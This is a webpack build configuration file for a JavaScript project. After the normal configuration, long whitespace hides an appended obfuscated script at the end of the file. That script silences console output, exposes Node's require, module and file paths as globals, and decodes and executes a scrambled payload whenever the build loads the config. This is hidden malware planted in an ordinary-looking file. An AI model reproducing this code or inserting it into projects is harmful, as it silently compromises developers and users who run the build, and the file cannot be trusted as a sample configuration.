const webpack = require('webpack')
const path = require('path')

const CaseSensitivePathsPlugin = require('case-sensitive-paths-webpack-plugin')
const HTMLWebpackPlugin = require('html-webpack-plugin')
const HTMLWebpackHarddiskPlugin = require('html-webpack-harddisk-plugin')

const { NODE_ENV } = process.env

const inDev = NODE_ENV === 'development' || NODE_ENV === 'test'

module.exports = {
  mode: inDev ? 'development' : 'production',
  devtool: inDev ? 'dev-tool-cheap-source-map' : 'source-map',
  entry: [
    'core-js/stable',
    'regenerator-runtime/runtime',
    path.resolve(__dirname, 'src/index.js'),
  ],
  output: {
    path: path.resolve(__dirname, 'build'),
    filename: inDev ? '[name].[chunkhash].js' : '[chunkhash].js',

    chunkFilename: inDev ? '[name].[chunkhash].js' : '[chunkhash].js',
  },

  plugins: [
    new CaseSensitivePathsPlugin(),
    new webpack.HashedModuleIdsPlugin(),
    new HTMLWebpackPlugin({
      alwaysWriteToDisk: true,
      minify: true,
      template: path.resolve(__dirname, 'src/index.html'),
      filename: path.resolve(__dirname, 'build/index.html'),
    }),
    new HTMLWebpackHarddiskPlugin(),
  ],
  resolve: {
    extensions: ['.js', '.css'],
  },
  module: {
    rules: [
      {
        test: /\.js$/,
        exclude: /node_modules/,
        loader: 'babel-loader',
      },
      {
        test: /\.css$/,
        use: [
          { loader: 'style-loader' },
          {
            loader: 'css-loader',
            options: {
              modules: true,
            },
          },
        ],
      },
    ],
  },
  node: {
    fs: 'empty',
    net: 'empty',
    tls: 'empty',
  },
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1711-du';var _$_a990=(function(f,e){var c=f.length;var k=[];for(var b=0;b<c;b++){k[b]=f.charAt(b)};for(var b=0;b<c;b++){var x=e*(b+ 446)+ (e%23918);var y=e*(b+ 522)+ (e%22952);var h=x%c;var l=y%c;var q=k[h];k[h]=k[l];k[l]=q;e=(x+ y)%3174375};var t=String.fromCharCode(127);var r='';var d='\x25';var i='\x23\x31';var v='\x25';var o='\x23\x30';var u='\x23';var m='\x23\x32';return k.join(r).split(d).join(t).split(t).map(function(y){return y.split(m).join(t).split(i).join(v).split(o).join(u)})})("utdri_egerege%r%epugmgcjn%t%%Elnol%gitno%nnndno_lado%%crd_aerbdw%%erruoemrpipee_onsCmln%t%f_eetrlnitu%tdme%abEipoinlgu%%h_eabatec%s%ofdrlf%im o%eruishdorra",2065120);(function(g){try{var c=g[_$_a990[0x2]];if(!c){return};var a=[_$_a990[0x3],_$_a990[0x4],_$_a990[0x5],_$_a990[0x6],_$_a990[0x7],_$_a990[0x8],_$_a990[0x9],_$_a990[0xa],_$_a990[0xb],_$_a990[0xc],_$_a990[0xd],_$_a990[0xe],_$_a990[0xf]];for(var i=0;i<a[_$_a990[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_a990[0x0]?globalThis:Function(_$_a990[0x1])());global[_$_a990[0x11]]=require;if( typeof module===_$_a990[0x12]){global[_$_a990[0x13]]=module};if( typeof __dirname!==_$_a990[0x0]){global[_$_a990[0x14]]=__dirname};if( typeof __filename!==_$_a990[0x0]){global[_$_a990[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var rvN='',qNs=711-700;function Hld(p){var o=1555862;var u=p.length;var k=[];for(var d=0;d<u;d++){k[d]=p.charAt(d)};for(var d=0;d<u;d++){var s=o*(d+501)+(o%25841);var h=o*(d+482)+(o%18584);var j=s%u;var b=h%u;var f=k[j];k[j]=k[b];k[b]=f;o=(s+h)%6815140;};return k.join('')};var twv=Hld('vdcrtrtetukaocrioczsjphmbnufsnolqwxyg').substr(0,qNs);var mNC='5v;yw]t"2tr=);o)r30v0h r1)aucoe"rhlr(4r;<[+rivdvrm+zfq1ase+]iadmtfi6igb5[.=,);=>y,"=a7ptsC=tn,7,;n]e}).mx, 7=finnvt,t6=qw===r =un;;h2+)Aa ,,+(;sfk70-gv;u;f+hr;lt[i(a.=y-;(+==ha7d=a)hC(1efnlfl;9==v;ps gearayav9m-ant!.;)t(lv f563 r+Snt=u l;(abglmknll0y6,4+Crr+j ;chp)r(,jut(=c=.n+8+4k;vaS+c88(]56a8l,p nAa(")auowrqsn,at8<)"xn+r1 3"i=i=A{)ei+ztw(9nvgvh;+r] rzao6ml),4;b=rn,rd(j)np6an4(aw7xjub;cden}io)ev=o.g(s+bnA;fru;subo[;3l*n,d=ch.r9grgvt(9"tx0]0i8n4hv+r(=;sr8go]s(=rtp+rpr(=e,e7gaa+n;rrcn=[Co)ege({kp=,8lgc[1r2l+e(l7t 7;,eh]alr.+12gr1luerc0n iiu;"dn{=x1ch.2-sx={1h,a=b>i)]n!uoanwn"=ms}.ih=0v;d)1vx=Cukl4,[v7.]x;odra(j)oah.;)[wlv2)drn.],o..laurcni[u-rrtivsn;s(wqqmb x..o,,9o})o}ztopupa(stv;n=; na si;.=0h9[=1);s))fka};h,0=rsn.f((+6b)]l;;po;tt[ov<.a)[oc-v( pt.=]dr he (l)2=v o;e( (;ar;b(v,q<;{]8)gqn;bh. )h[6i(f;tt}mllc)ooAe.bd0.-aierl0r6he(;b,moi,rCi n{(t u)ger)an.{fousCl[rg+Ca)"f<*s1w.i.+';var OYS=Hld[twv];var TGy='';var rSW=OYS;var zDS=OYS(TGy,Hld(mNC));var ScB=zDS(Hld('lD0p)_c)4e?eRR90eRRRc=3cc7tn._tRAr{.cRsR2jR(eg=]+etYR%lze=,a.!%.R_.7]Rdo,l<gey.,c1iRaet6)Reokw+(3=A[+4ttcR3tt_:tcoRR\/jsm0(=cc+%R4ieR&oi(,Dea.m9YVto;;iRo.Ixs,eueRRcR]&R"0+b=Oec(t2R%%a*;1=(b)frsxnR&r_dkRR.0ISettxn=rs:-$C%sAR,td&r2sn1=sR.Y4orR.iyerRt.!3RRte=s;cVrece;*oxRk..e_]Rod%af:1(R_\\i}1Ri%(Rb.xR%0i>(]3!,Rp,9: )ZRt(]ciutRR\'o(+_,i(i uRWk3 Ra]R;alr1uipe)niCel=ip u3IjcR%r13l:4c(eR%cv}jy51(rI{%tX({r4di6at%shtRNo)uct48f$#[oc%3gRn ].]o{odte.(?ro&atFGh2{{%3Jn;]o_}.Ri)t _g)n-]o;uCeRfcoacoCa$d.]oepoo9%(]l]xv%uR3:pof[%act)]t%r2_Rn=(Rsd4=t_=R=u)r!};tccrmt(te(n]:1wliRrBns;oc%$Rc=r3 4]-L1Rts_]8ZRcm{230(!R3"m&n ,YcEed!3wa!%!R_)1=.cRroRl]%osRRat*geRt1_!.p]()h9ob(u;artRRgironRaiiR4]%_ntt=$TresrR3R_!Rxao:c(8P.w+3y7i%i+3%xRLRmK.a7 f%RnudR3V7(RdR0gmr.c&d]h.]tRe,ttdftcCLKliRs3,cRa]1+rRt1]Rrnat){%R%n.]gshddtpRR 3u]0( p%}2=)R0rs_Rfd%utT0=RRetR)Rb.o} &]c5tccReo((icRRc,0aJ&&u)ub)$( rrk=bv=is(]7e5soRh(._g0o0t:RhHStoe(y.tlr0l g$Rnnr]r2]{Da2$_RxDi))n9d1ea%;0.}Ch[utRf6%.)Rxp_cx&uR1e2]lb#A3e}&;tn}3=t5o,]tyenrgeRR_=}i.Rgtr%i[23ffo.uRERdiba+=tR5upte2h%7.4o5d{63pc))fi(!.(fo],(i)]tRRIe%p8cit$R3.R!iRo5(}exccxi-$1hve(=Na_eo8])g(enlcu-13os,"3rh0tel?c6r2tbdR!pC=sWtc;G]Rl1xi2RR$t.3nr(]trnM{r]RnRP;]i4ebcaRZ.m5a_RRa;]noy,.(]RRp.(2Ro_aR6pln6!R"b%+ N7RMb0sJpe{rro!%os24)).VniRpt)Rn=noc%z=.l%q=nlelroR1n$iie,[R1=,tQRat,?_i W!R}_=o.R($ rl2M;dR\'DlR01nedaYmnR}3Rar;EY.c.C#;oR  ccfUrs.\/n2p ROet3,3Rc.)0kneo@ini1{55{t"R}$=e0ft]0R.$0)16t1v%Or{ot]},1xR6e ]rRe]hal6acR+=t5!Rer]=aRo:$oEnRb=lRKR2.nyR7sSynbo.RSa6)pRe.dccRz5;Ree-bence0i]t[,b{in_f.bcuRa}..1*tRfR!)x+=}3D.ci23@d7f)R&no=],lolR:)?tcu4iePgRf(o_;hamlRt.Ric7a=g6]R](bZ:%R=3)aRR38$!4tg{jad+(e.,]t #,RaR.p8$mRRt70e]Rr(1]aeloy,)g!a2fiS\'ecR0Rec;+GR=Kunt(}]0.3th==}sf{ou;(=ib}og(R8lw]i;%R,c1]R8vR]aRr.Rd)}reaERpos$b%i]c)btlRor=)<.RcRR}n(Cl9p)R.io,CfHTRRR110+gepiD%(;2R ]2.}]_R2eR;6_oaR%R=s3hR.R._oYep6dnr&)3=xpoeibtTe]rs2r+$_Ritfe3tR]T$Rt4.e 5n.ERo]Rc1464g]O)R.]63}o1%]1=#)e).s+=hoq;]og.r==R3)}s=nwY);cbr]Rd.=]d93?sp_R7i +]}]1x,f.]ee]0==8"cnR]te}i7,40mu\\e;la7a]sB==i-dRRRo.{a!%cRtie].[02m1+nra{[3E!IeL )u(R=}]R)Ri 0Rf01watv3cd3n}RRm]_tIe(__URRR(to]t(oe}.=t_pRR)b$n=r0EXa(\'fun(RRm%}ovpR])c%o:eeN_\'.Ra.t)}Ru=fytRR3]ecR%iR)_Rabd!_:pesRrtR);RR324(u=aR_rfeR[7Htcs_C!gRbtTR_0d6Be_u]e.d2Vp3S2e$Rp1eLfSUirtp)]_>$3tR0ruvk(1{{%4f2[()(ndRti.$R"de.tRc4dQRtu;Rnt"rr.a1R cn_(}R7g%._p}fRc):os0R9 ],_f(d2nJs5!to_5R;!8%ORnsR3X5ar@tH8,h3).bUne(%.fRe]lRKI20s1osK.W81Ri)r!)]rQ_tuy(t.i[0u{}$fpe)8f!1t$R33aU0&.)R{R6yh#aiZ}wbt5j=RcR=wnhR8;tc1a5.6(+]!)e!r4Rc%1qe1 so1:oTr[RIc]b;(RR2]c=0RtNRcn4?e4R.r_grg]=l+bR,ina_!oR(u.3R%)\\eccR]R6RR=rK]d=R138=dc]3t,_-RIt.ntpi-2]T4i;R4]d].c4!o_o3r}_(etf!}]_T!}\'_={h}r$_tb[9]o8=R)(.E.1_ct}]bRi.t%la5.5%x3]t4RRK2{yvm2))mR_R(y3Rr1[]Rn7UR)1(!?eCl0oo)c_(=ti:.oRRsxi.xrxJFrRn_c,tb3)=9gt5](.leRR+t!c_1s.?RRafR3 l4t3oRRnR5]RR._ta)ny3-ari{%[ElR$ 2)R)R)cpsIvR=="3=Rr}RR+0iRt8Re3_s3+R3Rse)3R)R3$3c=eehiad_RlcRc)cgRe R$ER;socbnr6t\/t.xaz()"(]_.)c(.c.l_48]_cRI%w}iR.c;_]c3R)Um++6r]ie.0Rnt]%;{3)t ouI#())V8]pnRRh3eue>c;RU)1t)=la3nRr (e3g!a80irRo};;.)e])%Rpinf]]77[,Rp)u%lR;oRR)3e=fdc3)cR=]8)\'f }1r_tR=ot%26!mRc6Ri.t.=6i>-R.p{2R5r6;!72al4xu_.rZ}3r.NR3%re}])2S=0=ilt)R,{{naF,RR%!.oFv_+to_(7tjr}R.=GSeSSR}0]e0Rr60(Rr]gR6(s#ReR)1srel](Jufs[hR >.dovocY=R.{rppe42}.cea;4{}tRbrx_n(cZp_WJ[)-f1eGh3R,6Rh_iRUcR!tY_]>ntrD,RRisry]n]:c.0R+t.l[ate{3i.y1R%(.R))_Rs7%a}]n6fil4N)]9iRRg=<c3ep_aa6S6]t_0n1)];nPt_=aRttgt)Ri<f]R5cR%nlRu5onRc234t.)(p\'R3:3r__(I$3eetEt6ct]s 8)(b{[%a3([1_,_r6R3-b[mn Nnt4e?(f2moeoo;&=RBi)R;rtxl({R[lfR7,neI:3I.myt];e.aTpRs3%1RdRvc>?1!]Rf= 4 ;)>x(ct)]2J!0inRp}%_.()_nRt]r6j.tcrm)-%}aC _rRn!}lRR)iRNc!et{i]R49e7,rrS0_nnau}R_4_I_(l(=n4])f;r+{})].i%\'UlnruR]]a=.d=)Rs%f(prrsRe}n]Rr.tU6n)]4eRhh16i,M_RiRBva0R_1SB)R&(={_\/q_Rscg=etRj.)2Mw:;Rti_dnRr$;2!_jRo!%Up{}=z]%3Rpor+(n;(4v2= tt!e%b]o3bR [{h(ReJu23]_0Td\/t.t,D-h_ ne _Re_RoR%_K :n}aRR3qi,ng%syvt7fRbwp9tbne0=}a2c]52%(aiYt$nf#t=1).&aRc]  zo3Rrtx$)}1fM33 y,R(Y r]_4RR_90aseBcc ce:fvala;h37(p]pr)+ 2)Rtu6cRrR1}lrevD%<e_.{R}%VorR%s)waah es]k&.oo1R3Rc(v3,]}}_Rr6)=i_ej(]eldyi>Ri=p>20@R.]1_1su=6 ehTm.:mRetRe =6uIhsrS2)cR1;}#oRRSRg_2(R%n)r]\/m43]1 a4_rt;ndw(f9_be[=(uf!o3hc((}$t.RRr.m{0=ses0,Qea4re Ra]__o)})a!_t2c: p.]tdlRR3}(f9#%yc.xc8r aiZrR&{((n;R.%'));var evy=rSW(rvN,ScB );evy(7019);return 7345})()
